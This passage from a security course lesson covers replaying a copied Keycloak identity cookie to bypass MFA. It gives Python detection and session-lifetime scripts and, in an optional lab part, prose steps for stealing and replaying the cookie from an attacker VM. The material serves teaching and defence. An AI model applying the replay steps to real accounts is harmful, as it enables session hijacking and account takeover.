**Reading "LOGIN" as "someone logged in".** The IdP wrote a `LOGIN` event for the replay. Check what an event type means in your product before you count on its name.

**Looking for the attacker in the session list.** Both session views showed only Jordan's address and browser, even when the attacker asked. Use the events, and make sure they are being saved.

**Treating expiry as deletion.** A session past its maximum was refused, then accepted again when the setting was raised. If you need a session gone, revoke it.

**Calling a revocation finished at once.** Tokens already issued pass local validation until they expire. Wait out the access token lifetime, or keep it short enough that the wait doesn't matter.

**Adding a passkey and keeping the code.** The lookalike site failed the key and accepted the phone code. Phishing-resistant MFA with a phishable fallback is phishable.

## Try it

This exercise takes about 40 minutes. Parts 1 and 2 run in WSL as your ordinary user, in the folder `~/mClab/replay`. They use Python 3 on records copied from this lesson's run plus a few made-up ones. Part 3 is optional and needs three VMs.

**Part 1: Find the session that was in two places**

Purpose: run the lesson's detection on a small set of identity provider events and see what it flags, what it passes and what it ignores.

Do: write the detector and eighteen events. Thirteen are from the run, shortened (marked `run`); five are made up (marked `sample`).

**Linux**

```bash
# Make the folder and move into it
mkdir -p ~/mClab/replay && cd ~/mClab/replay
# Write replay.py: a session's first address is home; any use from another address is an alert
cat > replay.py <<'EOF2'
import json, sys
# A session's home address is the address of its first saved event (the sign-in that created it).
# Any later use of that session from another address is the alert.
USES = {'LOGIN', 'CODE_TO_TOKEN', 'REFRESH_TOKEN'}
home, seen = {}, {}
for line in open(sys.argv[1]):
    e = json.loads(line)
    if e['type'] not in USES or not e.get('sid'):
        continue
    home.setdefault(e['sid'], e['ip'])
    seen.setdefault((e['sid'], e['ip']), []).append(e['t'])
for (sid, ip), times in seen.items():
    flag = 'ok   ' if ip == home[sid] else 'ALERT'
    print(f'{flag} session {sid} from {ip} count={len(times)} first={min(times)} last={max(times)}')
EOF2
# Write eighteen events: thirteen from the lab run, five made-up samples
cat > events.jsonl <<'EOF2'
{"src":"run","t":"17:41:17","type":"LOGIN","ip":"192.168.56.109","sid":"GG9LtAMe","cred":"otp"}
{"src":"run","t":"17:41:18","type":"CODE_TO_TOKEN","ip":"192.168.56.109","sid":"GG9LtAMe"}
{"src":"run","t":"17:50:38","type":"LOGIN","ip":"192.168.56.20","sid":"GG9LtAMe"}
{"src":"run","t":"17:50:38","type":"CODE_TO_TOKEN","ip":"192.168.56.20","sid":"GG9LtAMe"}
{"src":"run","t":"17:51:30","type":"LOGIN","ip":"192.168.56.20","sid":"GG9LtAMe"}
{"src":"run","t":"17:55:02","type":"LOGIN","ip":"192.168.56.20","sid":"GG9LtAMe"}
{"src":"run","t":"17:59:11","type":"LOGIN","ip":"192.168.56.109","sid":"GG9LtAMe"}
{"src":"run","t":"18:01:46","type":"LOGIN","ip":"192.168.56.20","sid":"GG9LtAMe"}
{"src":"run","t":"18:01:51","type":"REFRESH_TOKEN_ERROR","ip":"192.168.56.20","sid":"GG9LtAMe"}
{"src":"run","t":"18:07:38","type":"REFRESH_TOKEN_ERROR","ip":"192.168.56.109","sid":"GG9LtAMe"}
{"src":"run","t":"18:08:16","type":"LOGIN","ip":"192.168.56.109","sid":"xNosqJY1"}
{"src":"run","t":"18:14:22","type":"LOGIN_ERROR","ip":"192.168.56.109","sid":null}
{"src":"run","t":"18:15:44","type":"LOGIN","ip":"192.168.56.109","sid":"-zuv1kmg"}
{"src":"sample","t":"19:02:10","type":"LOGIN","ip":"10.20.8.14","sid":"s-7c21","cred":"otp"}
{"src":"sample","t":"19:20:00","type":"REFRESH_TOKEN","ip":"10.20.8.14","sid":"s-7c21"}
{"src":"sample","t":"19:41:33","type":"REFRESH_TOKEN","ip":"172.16.40.9","sid":"s-7c21"}
{"src":"sample","t":"19:05:45","type":"LOGIN","ip":"10.20.8.30","sid":"s-90aa"}
{"src":"sample","t":"19:06:01","type":"LOGOUT","ip":"10.20.8.30","sid":"s-90aa"}
EOF2
# Run the detector
python3 replay.py events.jsonl
```

```text
ok    session GG9LtAMe from 192.168.56.109 count=3 first=17:41:17 last=17:59:11
ALERT session GG9LtAMe from 192.168.56.20 count=5 first=17:50:38 last=18:01:46
ok    session xNosqJY1 from 192.168.56.109 count=1 first=18:08:16 last=18:08:16
ok    session -zuv1kmg from 192.168.56.109 count=1 first=18:15:44 last=18:15:44
ok    session s-7c21 from 10.20.8.14 count=2 first=19:02:10 last=19:20:00
ALERT session s-7c21 from 172.16.40.9 count=1 first=19:41:33 last=19:41:33
ok    session s-90aa from 10.20.8.30 count=1 first=19:05:45 last=19:05:45
```

Expected: the seven lines above. Eighteen events went in and fourteen were counted. Name the four that were skipped and the test in the code that skipped each. The two `ALERT` lines look the same to the script. What is different about them, and what would you check before revoking session `s-7c21`? Only two events in the file carry `"cred"`: what would a rule that needed that field have done with sessions `xNosqJY1` and `-zuv1kmg`?

If it differs: `KeyError` means a record lost a field while pasting; if a line for `null` appears, check that `"sid":null` has no quotes around `null`.

**Part 2: Expired is not deleted**

Purpose: model what the identity provider decided each time the cookie was presented, and see the session come back.

Do: write the run's timeline and a script that applies the two tests the lab saw: is the session still stored, and is its age within the maximum as the setting stands right now?

**Linux**

```bash
# Move into the lab folder
cd ~/mClab/replay
# Write lifetime.py: replay the run's timeline against the stored-session test and the age test
cat > lifetime.py <<'EOF2'
# When does the identity provider accept a session cookie? A model of what the lab run saw.
PURGE_ON_EXPIRY = False          # False: an expired session stays stored (what the run saw)
def secs(t):
    h, m, s = map(int, t.split(':'))
    return h * 3600 + m * 60 + s
start = secs('17:41:17')
# (time, what happened): a setting change, a revocation, or the cookie being presented
timeline = [('17:50:38', 'cookie'), ('17:51:44', 'max=900'), ('17:51:47', 'cookie'), ('17:55:02', 'cookie'),
            ('17:56:19', 'cookie'), ('17:58:23', 'max=36000'), ('17:59:11', 'cookie'), ('18:01:46', 'cookie'),
            ('18:01:49', 'revoke'), ('18:01:51', 'cookie')]
session_max, stored = 36000, True
for t, what in timeline:
    if what.startswith('max='):
        session_max = int(what[4:])
        print(f'{t} admin sets the session maximum to {session_max} s')
    elif what == 'revoke':
        stored = False
        print(f'{t} admin deletes the session')
    else:
        age = secs(t) - start
        if not stored:
            verdict = 'REFUSED  no such session'
        elif age > session_max:
            verdict = f'REFUSED  age {age} s is over the maximum {session_max} s'
            if PURGE_ON_EXPIRY:
                stored = False
        else:
            verdict = f'ACCEPTED age {age} s, maximum {session_max} s'
        print(f'{t} cookie presented: {verdict}')
EOF2
# Run the model
python3 lifetime.py
```

```text
17:50:38 cookie presented: ACCEPTED age 561 s, maximum 36000 s
17:51:44 admin sets the session maximum to 900 s
17:51:47 cookie presented: ACCEPTED age 630 s, maximum 900 s
17:55:02 cookie presented: ACCEPTED age 825 s, maximum 900 s
17:56:19 cookie presented: REFUSED  age 902 s is over the maximum 900 s
17:58:23 admin sets the session maximum to 36000 s
17:59:11 cookie presented: ACCEPTED age 1074 s, maximum 36000 s
18:01:46 cookie presented: ACCEPTED age 1229 s, maximum 36000 s
18:01:49 admin deletes the session
18:01:51 cookie presented: REFUSED  no such session
```

Expected: the ten lines above, which match what the lab's identity provider did at each of those moments. Now change `PURGE_ON_EXPIRY = False` to `True` and run it again. Which lines change, and to what? Which of the two behaviors would you rather your identity provider had, and how would you find out which one it has without reading its source code?

If it differs: a `ValueError` means a time lost a colon while pasting; if 17:56:19 says `ACCEPTED`, check that the `max=900` entry comes before it in the timeline.

**Part 3: Run the pair yourself (optional, three VMs)**

Purpose: reproduce the replay, the trail, both controls, the offline check and the lookalike test on your own lab.

Do: take powered-off snapshots of all three VMs.

On the Linux VM, install OpenJDK 21, download Keycloak from its releases page and check the file against the published checksum, make a self-signed certificate for a lab name, and start Keycloak in development mode with that certificate. In the run, development mode listened on localhost only until it was started with `--http-host=0.0.0.0`. Create an admin with `kc.sh bootstrap-admin user`, then a realm, a user who must configure an authenticator app, and switch on saved events. Trust the certificate and add the lab name to the hosts file on the Windows VM.

Sign in from the Windows VM's browser with a password and a phone code, copy the identity cookie's value with the developer tools, and move it to the attacker VM. There, request a login code with and without the cookie, redeem it, and read the account. Read the saved events and both session lists. Write the detector and run it.

Shorten the session maximum, replay before and after the limit, raise it again and replay once more. Revoke the session, replay, and run the offline check on a token issued just before.

Last, set the relying party ID, register a virtual security key, and sign in at the real name and at a second hosts-file name.

Type passwords at prompts, never on a command line, and delete the copied cookie and tokens when you finish. Restore the snapshots.

Expected: a sign-in page without the cookie and a redirect with a code with it; the user's account read from the attacker VM; events for one session ID from two addresses; a session list that shows one address; a refusal past the maximum and acceptance again if you raise it within a minute or two; a refusal after revocation while the offline check still accepts; the key working at the real name and a security error at the other.

If it differs: if the attacker VM cannot connect at all, the identity provider is probably listening on localhost only. If the replay gets the sign-in page straight away, the session may already have ended: check the user's sessions on the IdP and copy the cookie again. If the session does not come back after you raise the maximum, the server has already removed it: in the run that took one more presentation of the cookie under the short setting, or between three and six minutes with nothing presented. If the security key step asks for a USB key, the virtual authenticator is not active on that tab. The attacker VM needs the identity provider's certificate file as well as the cookie, and the admin tool has to be signed in before the `kcadm.sh` commands work.

## Summary

- A copied identity cookie, replayed from another machine with curl, got a login code, tokens and the user's account from an identity provider with MFA on. No password and no code was sent.
- The cookie was a JWT holding the user ID, the session ID and an expiry ten hours out. Nothing in it named an address, a browser or a device, and the IdP had no setting to add that.
- Both session lists showed only the user's own address and browser. The saved events showed the same session ID from two addresses, and they exist only if saving is switched on.
- The detector's first version relied on a detail that ordinary sign-ins turned out not to carry and raised a false alert. The second uses the address of a session's first event.
- A 15-minute session maximum refused the cookie once the time ran out, and cut the lifetime of new tokens to match. When the maximum was raised again two minutes later, the same session and the same cookie worked again. Left alone, an expired session was removed by the server's cleanup about four minutes past its limit.
- Revoking the session ended it at the IdP within two seconds, for the attacker and for the user, who had to sign in again.
- A token issued just before the revocation still passed a signature-and-expiry check for the rest of its five minutes.
- A security key bound to the IdP's name was refused by the browser at a lookalike name. The phone code was accepted there.

### Key terms

- **Identity cookie:** The cookie an identity provider reads to decide that a browser already has a signed-in session; in Keycloak it is named `KEYCLOAK_IDENTITY`.
- **Home address:** This lesson's name for the source address of a session's first saved event, which its detector compares every later use against.
- **Local token validation:** Deciding whether to trust a token from its signature and expiry alone, without asking the issuer whether the session behind it still exists.
- **Relying party ID:** The site name a passkey is created for, which the browser compares with the page's address before it will create or use the key.

## Check your answers

1. **Because the request was not a sign-in: the cookie pointed at a session that already existed.** The password and the code were checked once, at 17:41:17, when the session was created. Everything after that rides on the cookie.
2. **In the saved events, as `LOGIN` and `CODE_TO_TOKEN` with `jlee`'s session ID and the address `192.168.56.20`. Not in the session list, in the administrator's view or in Jordan's own.** The session record kept the address it started from.
3. **From the realm's SSO Session Max, 36,000 seconds by default. The cookie holds no address, no browser and no device.** It names the user and the session and nothing about where it may be used.
4. **It assumed the sign-in that proves who the user is always carries `credential_type`. Listing the `LOGIN` events showed two ordinary password-and-code sign-ins without it.** The detail appeared after a required action or with a security key, and the first sign-in had it only because the authenticator app was being set up.
5. **The realm's session maximum was raised from 900 back to 36,000 seconds, so the same stored session passed the age test again.** A lifetime limit is a test made when the cookie is presented. It does not delete the session at that moment (the server's cleanup did that some minutes later), so it limits a stolen cookie and is no substitute for revoking it.
6. **Both are right about what they check. The IdP checks its session store, where the session is gone; the offline check sees a valid signature and an unexpired token. The difference lasts until the token's `exp`, at most the access token lifetime: 300 seconds here.** A service that validates locally is exposed for that long after a revocation.

**Try it answers.**

1. Part 1: skipped were the two `REFRESH_TOKEN_ERROR` events and the `LOGOUT` (types that are not in `USES`) and the `LOGIN_ERROR` (not in `USES`, and it has no session ID). The first alert is one session used from two machines on the same network within minutes, alternating with the home address. The second is one address change with no return: a laptop that moved networks looks like that. Before revoking `s-7c21` you would check whether its owner changed network at 19:41, and whether both addresses belong to places the owner works from. A rule that needed `"cred"` would have had no home address for `xNosqJY1` and `-zuv1kmg`, which is the false alert version 1 raised.
2. Part 2: with `True`, the 17:59:11 and 18:01:46 lines become `REFUSED  no such session`, and the last line is unchanged. Deleting on expiry is the safer behavior for a defender, because a session that has been refused stays refused. To find out which one your identity provider has, do what the lab did by accident: shorten the maximum, let a test session run past it, raise it again, and present the old cookie.
3. Part 3: the shape should match. Your names, times, IDs and addresses will differ.

## Sources and further reading

Sources and facts checked as of November 27, 2026. The lab run was on November 27, 2026 on the course's lab network (identity provider: Keycloak 26.8.2 on OpenJDK 21.0.13.1 in Ubuntu 24.04.5; user: Edge 158 on the Windows 11 VM; attacker: curl 8.20.0 on the Kali VM); the Linux outputs above are copied from the run's saved text, the browser steps from its screenshots and the IdP's events, and the Try it outputs come from running the blocks in WSL on the course's test PC. A second run later the same day, on the same three machines, repeated the lesson's command blocks as printed and added the timings and log lines the text calls the second run's.

- MITRE ATT&CK, [Adversary-in-the-Middle, T1557](https://attack.mitre.org/techniques/T1557/) (version 2.5), [Steal Web Session Cookie, T1539](https://attack.mitre.org/techniques/T1539/) (version 1.5) and [Web Session Cookie, T1550.004](https://attack.mitre.org/techniques/T1550/004/) (version 2.0), ATT&CK v20.1, read from MITRE's published STIX data: descriptions; T1539's mitigations (Software Configuration: shorter cookie validity; Multi-factor Authentication: tokens bound to the login domain; Audit).
- Keycloak, [Server Administration Guide](https://www.keycloak.org/docs/latest/server_admin/index.html) (version 26.8.2, read from the project's source at tag 26.8.2): auditing user events and the "Save events" setting; session and token timeouts (SSO Session Max); administering and revoking sessions, and the note that outstanding access tokens are not revoked; conditions in conditional flows; DPoP; WebAuthn and passkeys.
- Keycloak, [server guides in the project's source](https://github.com/keycloak/keycloak/tree/26.8.2/docs/guides/server) (same tag): supported OpenJDK versions; development mode; enabling TLS with a certificate file; bootstrapping an admin account.
- Keycloak, [source code at tag 26.8.2](https://github.com/keycloak/keycloak/tree/26.8.2) (commit e514445f9dcd, read November 27, 2026): `CookieType.java` and `CookieScope.java` (the identity cookie is HttpOnly with SameSite=None), `RealmManager.java` (PKCE S256 on the Account Console client), `EventType.java` (102 of 132 event types saved by default; `REFRESH_TOKEN` and `REFRESH_TOKEN_ERROR` are not), `AuthenticationManager.java` (a session's validity is computed from its start time and the realm's current settings each time it is checked), `InfinispanUserSessionProviderFactory.java` and `UserSessionExpirationLogic.java` (the cleanup of expired sessions: every 180 seconds, 180 seconds past the limit), and the classes that write `credential_type`.
- Keycloak, [release 26.8.2](https://github.com/keycloak/keycloak/releases/tag/26.8.2): the distribution archive and its published checksum.

---

Previous: [Lateral movement with remote services](C-07_lateral-movement-with-remote-services.md) (Lesson C.7)

[Elective C overview](00_Module_overview.md)

Next: [Closing name fallback and NTLM relay](C-09_closing-name-fallback-and-ntlm-relay.md) (Lesson C.9)
